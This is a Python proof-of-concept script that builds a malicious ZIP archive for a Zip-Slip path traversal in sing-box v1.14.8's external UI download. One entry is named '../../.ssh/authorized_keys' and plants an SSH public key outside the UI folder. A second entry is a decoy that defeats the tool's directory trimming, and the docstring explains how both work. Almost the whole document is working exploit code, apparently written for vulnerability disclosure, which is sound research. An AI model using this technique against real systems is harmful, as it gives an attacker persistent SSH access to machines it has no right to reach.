#!/usr/bin/env python3
"""Build the hostile external-UI ZIP used by the PoC.

Entry 1 is a classic Zip-Slip name: "../../.ssh/authorized_keys". Python's
zipfile stores the name literally, and sing-box v1.14.8's downloadZIP() joins
it onto the external_ui directory without a confinement check, so the file is
written two levels above the UI root.

Entry 2 is a benign decoy with a different top-level component so that
zipIsInSingleDirectory() returns false and the leading-directory trim does not
strip our ".." components.
"""
import sys
import zipfile

out = sys.argv[1]
with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr(
        "../../.ssh/authorized_keys",
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISingWormholeExampleKeyNotReal "
        "SINGWORMHOLE-PWNED attacker@example\n",
    )
    z.writestr("web/index.html", "<html><body>legit UI</body></html>\n")
print("wrote hostile zip:", out)
